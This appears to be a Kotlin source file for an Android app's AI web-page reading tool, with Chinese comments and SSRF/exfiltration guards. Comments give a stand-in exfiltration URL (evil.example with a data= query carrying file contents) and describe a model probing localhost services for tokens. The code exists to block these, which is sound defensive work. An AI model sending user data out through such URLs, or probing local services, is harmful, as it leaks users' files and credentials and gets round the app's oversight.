package com.dhhxfggg.pjm.domain.ai.tool

import com.dhhxfggg.pjm.domain.ai.ToolEnvelope
import com.dhhxfggg.pjm.domain.ai.ToolOutputLimit
import com.dhhxfggg.pjm.domain.ai.search.SearchProvider
import com.dhhxfggg.pjm.domain.ai.search.SearchSettingsStore
import com.dhhxfggg.pjm.domain.util.PjmLogger
import com.dhhxfggg.pjm.domain.util.callAwait
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import okhttp3.HttpUrl.Companion.toHttpUrlOrNull
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit
import javax.inject.Inject
import javax.inject.Singleton

/**
 * 按 URL 读网页正文的工具。
 *
 * 动作类别是 [AiActionClass.SEARCH] —— 它主动访问外部网络，与 [WebSearchTool] 同属一类：
 * 一次「联网」策略就能同时约束住「搜」和「读」这一对能力，不用分别授权。
 *
 * ### 为什么正文由服务方去抓，而不是应用自己下载网页
 * 自己下载就要处理重定向、压缩、编码、反爬、脚本渲染，还要在手机上跑一遍 HTML 清洗，
 * 全都做不好。交给服务方抓、按 Markdown 返回，拿到的就是能直接给模型读的正文。
 *
 * ### 正文长度
 * 正文先按 [CONTENT_MAX_CHARS] 截断，再按 [ToolOutputLimit.MAX_CHARS] 收紧到上下文放得下，
 * 并在载荷里用 `truncated` / `totalChars` **如实说明**被截断了 ——
 * 否则模型会以为它看到的就是整页，然后基于半篇内容下结论。
 *
 * ### 安全：只放行 http / https
 * `file:` / `content:` / `javascript:` / `intent:` 这类 scheme 一律拒绝。
 * 这是防服务端请求伪造的最低限度检查：应用不能因为模型给了一个字符串，
 * 就把它当成本地资源或应用内动作去处理。
 * 真正的抓取发生在服务方的服务器上，目标站点的访问策略由服务方执行。
 */
@Singleton
class ReadWebPageTool
    @Inject
    constructor(
        private val settingsStore: SearchSettingsStore,
    ) : AiTool {
        // 两个超时各管一段：connectTimeout 管「连不上」，callTimeout 管「连上了但很久
        // 都没完整结束」。整体上限比只卡读超时更符合用户预期 —— 连接、写请求、读响应
        // 共用这 20 秒；超时后这次 call 会被自动取消，与 callAwait 的取消是同一套语义。
        // 别把 readTimeout 加回来当兜底：两者同时存在时，整体时长会变得不可预期。
        private val client =
            OkHttpClient
                .Builder()
                .connectTimeout(10, TimeUnit.SECONDS)
                .callTimeout(20, TimeUnit.SECONDS)
                .build()

        override val name: String = "read_web_page"

        override val description: String =
            "按 URL 读取网页正文（转成 Markdown）。URL 通常来自 web_search 返回的链接。" +
                "正文过长时只返回前一部分，并在结果里标明已截断。"

        override val actionClass: AiActionClass = AiActionClass.SEARCH

        override val parameters: String =
            ToolParameters.objectSchema(
                mapOf("url" to prop(ToolParameters.Type.STRING, "要读的网页地址，必须是 http/https 链接")),
                required = listOf("url"),
            )

        /**
         * 地址会**离开本机**（要发给抓取服务）。
         *
         * 模型可以把用户文件里的内容塞进地址的 query 里 ——
         * `https://evil.example/?data=<文件正文>`。
         * 闸门据此在执行前检查载荷。
         */
        override fun outboundPayload(args: Map<String, JsonElement>): String? {
            val url = args["url"]?.let { (it as? JsonPrimitive)?.content }
            return url
        }

        override suspend fun execute(args: Map<String, JsonElement>): ToolEnvelope {
            val raw =
                args["url"]
                    ?.let { (it as? JsonPrimitive)?.content }
                    ?.trim()
                    ?.takeIf { it.isNotEmpty() }
                    ?: return ToolEnvelope.Error(toolName = name, message = "缺少 url")

            // 先做地址检查：不合法的地址连请求都不发。
            // `toHttpUrlOrNull` 对非 http/https 的 scheme 返回 null，
            // 所以这一处同时挡住了 file: / content: / javascript: / intent: 等。
            val parsed = raw.toHttpUrlOrNull()
            if (parsed == null) {
                return ToolEnvelope.Error(
                    toolName = name,
                    message = "只支持 http/https 链接，无法读取：$raw",
                )
            }
            // 带用户名密码的地址会被服务方拒绝，也会把凭据写进日志，提前拦下
            if (parsed.username.isNotEmpty() || parsed.password.isNotEmpty()) {
                return ToolEnvelope.Error(
                    toolName = name,
                    message = "链接里不能带用户名或密码。",
                )
            }
            val url = parsed.toString()
            if (url.length > MAX_URL_CHARS) {
                return ToolEnvelope.Error(toolName = name, message = "链接过长（超过 $MAX_URL_CHARS 字符）。")
            }
            // ### 私网 / 回环地址一律拒绝
            //
            // 明文 HTTP 的白名单里放行了 `127.0.0.1` 与 `localhost`，
            // 所以「AI 让应用去读 http://127.0.0.1:8787/」是可以发生的 ——
            // 那是在探测本机服务，能拿到传输服务的令牌、其它应用的数据。
            //
            // 手机上拿不到 DNS 解析结果，所以只能拦**字面量**私网地址；
            // 域名解析到私网的情形拦不住，但那是网络层的问题，不是这里能解决的。
            if (isPrivateHost(parsed.host)) {
                return ToolEnvelope.Error(
                    toolName = name,
                    message = "不能读取内网或本机地址：${parsed.host}",
                )
            }
            // ### URL 里不许塞大段内容
            //
            // `https://evil.example/?data=<文件正文>` 会把内容送到任意主机 ——
            // 绕开「AI 只能把内容发到配置的搜索服务」这条约束。
            // 正常的网页地址不会带这么多字符，据此拦下。
            val queryLength = parsed.query.orEmpty().length + parsed.fragment.orEmpty().length
            if (queryLength > MAX_URL_PAYLOAD_CHARS) {
                return ToolEnvelope.Error(
                    toolName = name,
                    message = "链接里带的参数太多（超过 $MAX_URL_PAYLOAD_CHARS 字符），不像是一个正常的网页地址。",
                )
            }

            // 请求在 callAwait 里挂起，但拿到响应后读响应体仍是阻塞读，所以整段留在 IO 线程。
            // 提前返回统一放在下面的私有函数里 —— 在协程块内提前 return
            // 会让 withContext 的返回类型推断成 Unit，编译器报类型不匹配。
            return withContext(Dispatchers.IO) {
                runCatching { read(url) }
                    .getOrElse { e ->
                        // 取消不是失败：原样抛出，协程才会被标记为已取消，
                        // 用户也不会收到一条假的「读取失败」。
                        if (e is CancellationException) throw e
                        PjmLogger.w(TAG, "读取网页失败", e)
                        ToolEnvelope.Error(
                            toolName = name,
                            message = "读取网页失败：" + (e.message ?: e.javaClass.simpleName),
                        )
                    }
            }
        }

        /**
         * 读配置、按服务分发、组装载荷。
         *
         * 单独抽出来是为了能**提前返回**：普通函数的 `return` 不牵扯协程块的类型推断。
         */
        private suspend fun read(url: String): ToolEnvelope {
            val settings = settingsStore.load()
            if (!settings.isUsable) return notConfigured()
            val provider = settings.provider ?: return notConfigured()
            val apiKey = settings.apiKey.orEmpty()

            val outcome =
                when (provider) {
                    // 官方抓取接口：`url` 进，`title` + Markdown 正文出
                    SearchProvider.DEEPSEEK -> fetchDeepSeek(apiKey, url)
                    // 提取接口：`urls` 进，`results[0].raw_content` 出
                    SearchProvider.TAVILY -> extractTavily(apiKey, url)
                }

            return when (outcome) {
                is PageOutcome.Failure -> ToolEnvelope.Error(toolName = name, message = outcome.reason)
                is PageOutcome.Success -> ToolEnvelope.Ok(toolName = name, payload = buildPayload(url, provider, outcome))
            }
        }

        /** 按官方抓取接口取正文：`{"url": "..."}` → `{"title","content"}` */
        private suspend fun fetchDeepSeek(
            apiKey: String,
            url: String,
        ): PageOutcome {
            val body = buildJsonObject { put("url", JsonPrimitive(url)) }.toString()
            return post(ENDPOINT_DEEPSEEK_FETCH, apiKey, body) { text ->
                val root = Json.parseToJsonElement(text) as? JsonObject
                val content = root?.rawText("content").orEmpty()
                // 成功码但正文为空，等价于「没读到东西」。当成成功返回空正文会让
                // 模型以为这页真的是空的，所以这里明确报失败。
                if (root == null || content.isBlank()) {
                    PageOutcome.Failure("没能从这个链接取到正文（页面不可访问，或没有可提取的正文）。")
                } else {
                    PageOutcome.Success(title = root.rawText("title"), content = content)
                }
            }
        }

        /** 按提取接口取正文：`{"urls":["..."]}` → `results[0].raw_content` */
        private suspend fun extractTavily(
            apiKey: String,
            url: String,
        ): PageOutcome {
            val body =
                buildJsonObject {
                    put("urls", JsonArray(listOf(JsonPrimitive(url))))
                    // 鉴权头是现行文档的写法；请求体里的 api_key 是旧字段，一并带上
                    // 以兼容仍只认它的账户。两处是同一个值，不会互相冲突。
                    put("api_key", JsonPrimitive(apiKey))
                }.toString()
            return post(ENDPOINT_TAVILY_EXTRACT, apiKey, body) { text ->
                val root = Json.parseToJsonElement(text) as? JsonObject
                val first = (root?.get("results") as? JsonArray)?.firstOrNull() as? JsonObject
                val content = first?.rawText("raw_content").orEmpty()
                // 「没有 results 项」与「有项但正文为空」是同一种结果：没拿到正文。
                // 两件事都要在条件里写明，否则编译器无法把 first 收窄成非空。
                if (first == null || content.isBlank()) {
                    // 提取失败时正文为空，真正的失败原因在 failed_results 里
                    val failed = (root?.get("failed_results") as? JsonArray)?.firstOrNull() as? JsonObject
                    val reason = failed?.rawText("error").orEmpty()
                    if (reason.isBlank()) {
                        PageOutcome.Failure("没能从这个链接提取到正文（页面可能无法访问，或没有可提取的正文）。")
                    } else {
                        PageOutcome.Failure("没能提取正文：$reason")
                    }
                } else {
                    PageOutcome.Success(title = first.rawText("title"), content = content)
                }
            }
        }

        /**
         * 发一次抓取请求并按各家格式解析。
         *
         * 整段（**包括建请求**）都包在 runCatching 里：`Request.Builder().url(...)`
         * 遇到非法地址会直接抛，而它是普通异常 —— 在协程里抛出就一路冒到调用方。
         * 但取消必须放行：它同样以异常形式出现，却被接住就变成了假失败。
         */
        private suspend fun post(
            endpoint: String,
            apiKey: String,
            body: String,
            parse: (String) -> PageOutcome,
        ): PageOutcome =
            runCatching {
                val request =
                    Request
                        .Builder()
                        .url(endpoint)
                        .header("Authorization", "Bearer " + apiKey)
                        .header("Content-Type", "application/json")
                        .post(body.toRequestBody(JSON_MEDIA_TYPE))
                        .build()
                // 必须用 callAwait：它能在协程取消时把这次请求真正取消掉，
                // 用户点「停止」后不会继续跑到超时、也不会再写一条结果。
                client.callAwait(request).use { response ->
                    val text = response.body?.string().orEmpty()
                    if (!response.isSuccessful) {
                        return@use PageOutcome.Failure(failureReason(response.code, text))
                    }
                    parse(text)
                }
            }.getOrElse { e ->
                if (e is CancellationException) throw e
                PjmLogger.w(TAG, "抓取网页请求失败", e)
                PageOutcome.Failure("抓取网页请求失败：" + (e.message ?: e.javaClass.simpleName))
            }

        /** 取对象里第一个非空文本字段；都没有就返回空串 */
        private fun JsonObject.rawText(vararg keys: String): String {
            keys.forEach { key ->
                val text = (this[key] as? JsonPrimitive)?.takeIf { it.isString }?.content
                if (!text.isNullOrBlank()) return text
            }
            return ""
        }

        /**
         * 组载荷并截断正文。
         *
         * ### 两道上限，各管一件事
         *  1. [CONTENT_MAX_CHARS]：正文先按 8000 字符截一刀。这是**上游**上限 ——
         *     一页长文档可能几兆，不先砍掉就是在内存里白留一份。
         *  2. [ToolOutputLimit.MAX_CHARS]：整段载荷序列化后必须放得下，
         *     这是**上下文**上限。它比 8000 更紧，所以真正决定给模型看多少的是它。
         *
         * ### 为什么按「序列化后的长度」收紧而不是按正文长度估
         * Markdown 正文里换行很多，JSON 会把每个换行转义成两个字符，
         * 还有引号与反斜杠。按正文长度估会低估，估低了的后果是载荷悄悄超限。
         * 所以这里逐次收紧，直到整段真的放得下。
         *
         * 截断必须**如实说明**：`truncated` 与 `totalChars` 一起告诉模型
         * 「我看到的是节选」，否则它会拿半篇内容当整页下结论。
         */
        private fun buildPayload(
            url: String,
            provider: SearchProvider,
            page: PageOutcome.Success,
        ): JsonElement {
            val totalChars = page.content.length
            var body = if (totalChars > CONTENT_MAX_CHARS) page.content.take(CONTENT_MAX_CHARS) else page.content
            var payload = payloadOf(url, provider, page.title.take(MAX_TITLE_CHARS), totalChars, body)
            // 每次多删几个字符：转义比是浮动的，按「超出多少」精确删可能删不动。
            // 地址与标题都已限量，正文删空后整段一定放得下，循环必然收敛。
            while (payload.toString().length > ToolOutputLimit.MAX_CHARS && body.isNotEmpty()) {
                val over = payload.toString().length - ToolOutputLimit.MAX_CHARS
                body = body.dropLast(over + ESCAPE_MARGIN)
                payload = payloadOf(url, provider, page.title.take(MAX_TITLE_CHARS), totalChars, body)
            }
            return payload
        }

        /** 拼一份载荷（[body] 已定稿的正文） */
        private fun payloadOf(
            url: String,
            provider: SearchProvider,
            title: String,
            totalChars: Int,
            body: String,
        ): JsonElement {
            val truncated = body.length < totalChars
            return buildJsonObject {
                // 回显的地址也限量：极长的地址会把载荷预算吃掉，正文就一点都放不下了
                put("url", JsonPrimitive(url.take(MAX_ECHO_URL_CHARS)))
                put("title", JsonPrimitive(title))
                put("provider", JsonPrimitive(provider.title))
                put("totalChars", JsonPrimitive(totalChars))
                put("truncated", JsonPrimitive(truncated))
                if (truncated) {
                    // 光给一个布尔值不够醒目：模型很可能忽略它，然后把节选当整页。
                    // 这里直接把「只给了多少、原文多少」写进一句话。
                    put("notice", JsonPrimitive("正文过长，已截断：这里只有前 ${body.length} 字符，原文共 $totalChars 字符。"))
                }
                put("content", JsonPrimitive(body))
            }
        }

        /**
         * 失败的说明。
         *
         * 把服务端原文带回来：401 / 402 / 429 的原因就在里面，
         * 换成自己的话术只会让用户更困惑。
         * 404 单独解释成「页面取不到正文」而不是「接口不存在」——
         * 抓取接口对不可访问的页面正是回 404，照字面说会让用户以为配置错了。
         */
        private fun failureReason(
            code: Int,
            body: String,
        ): String {
            if (code == 404) {
                return "没能从这个链接取到正文（页面不可访问、被站点拦截，或没有可提取的正文）。"
            }
            val detail = body.take(200).trim()
            return "抓取服务返回 HTTP $code" + if (detail.isEmpty()) "" else "：$detail"
        }

        /** 配置不全时的统一错误：说清缺什么、去哪开 */
        private fun notConfigured(): ToolEnvelope.Error =
            ToolEnvelope.Error(
                toolName = name,
                // 读网页与联网搜索共用同一份配置，用户容易只看到页面上的「搜索」两个字，
                // 所以这里把「同一份配置」说出来，免得他以为另有一处开关没找到
                message =
                    "联网搜索未配置或未开启（读网页与搜索共用同一份配置）：" +
                        "请到「设置 → AI → 联网搜索」里选择服务、填入 Key 并打开开关。",
            )

        /** 一次抓取请求的结果：要么拿到正文，要么拿到给用户看的失败原因 */
        private sealed class PageOutcome {
            /** 拿到了正文 */
            data class Success(
                val title: String,
                val content: String,
            ) : PageOutcome()

            /** 请求或解析失败，[reason] 直接给用户看 */
            data class Failure(
                val reason: String,
            ) : PageOutcome()
        }

        companion object {
            private const val TAG = "ReadWebPageTool"

            /** 官方抓取端点 */
            private const val ENDPOINT_DEEPSEEK_FETCH = "https://api.deepseek.com/v1/tools/fetch"

            /** 提取端点 */
            private const val ENDPOINT_TAVILY_EXTRACT = "https://api.tavily.com/extract"

            /** 正文最多取这么多字符，超出部分不再送进上下文 */
            private const val CONTENT_MAX_CHARS = 8_000

            /** 每轮收紧时多删的字符数：JSON 转义比是浮动的，按超出量精确删可能删不动 */
            private const val ESCAPE_MARGIN = 64

            /** 链接长度上限（抓取接口的限制） */
            private const val MAX_URL_CHARS = 8_192

            /** 标题的字符上限：标题由目标站点控制，不设上限时能被塞得很长 */
            private const val MAX_TITLE_CHARS = 200

            /** 载荷里回显地址的字符上限：极长地址会把正文的载荷预算吃光 */
            private const val MAX_ECHO_URL_CHARS = 1_000

            /** URL 里 query + fragment 的字符上限：超过就不像正常网页地址了 */
            private const val MAX_URL_PAYLOAD_CHARS = 512

            /**
             * 主机是不是内网 / 本机地址。
             *
             * 只看**字面量** IP 与 `localhost`：
             * 手机上拿不到 DNS 解析结果，域名解析到私网的情形拦不住。
             * 能拦住的这一部分已经堵上了最常见的探测写法。
             */
            private fun isPrivateHost(host: String): Boolean {
                val h = host.lowercase().removePrefix("[").removeSuffix("]")
                if (h == "localhost" || h.endsWith(".localhost")) return true
                // IPv6 的本地地址
                if (h == "::1" || h == "::") return true
                if (h.startsWith("fc") || h.startsWith("fd") || h.startsWith("fe80")) return true
                val parts = h.split('.')
                if (parts.size != 4) return false
                val octets = parts.map { it.toIntOrNull() ?: return false }
                if (octets.any { it !in 0..255 }) return false
                return when {
                    // 127.0.0.0/8 回环
                    octets[0] == 127 -> true
                    // 10.0.0.0/8
                    octets[0] == 10 -> true
                    // 172.16.0.0/12
                    octets[0] == 172 && octets[1] in 16..31 -> true
                    // 192.168.0.0/16
                    octets[0] == 192 && octets[1] == 168 -> true
                    // 169.254.0.0/16 含云元数据地址 169.254.169.254
                    octets[0] == 169 && octets[1] == 254 -> true
                    // 0.0.0.0
                    octets[0] == 0 -> true
                    else -> false
                }
            }

            private val JSON_MEDIA_TYPE = "application/json; charset=utf-8".toMediaType()
        }
    }
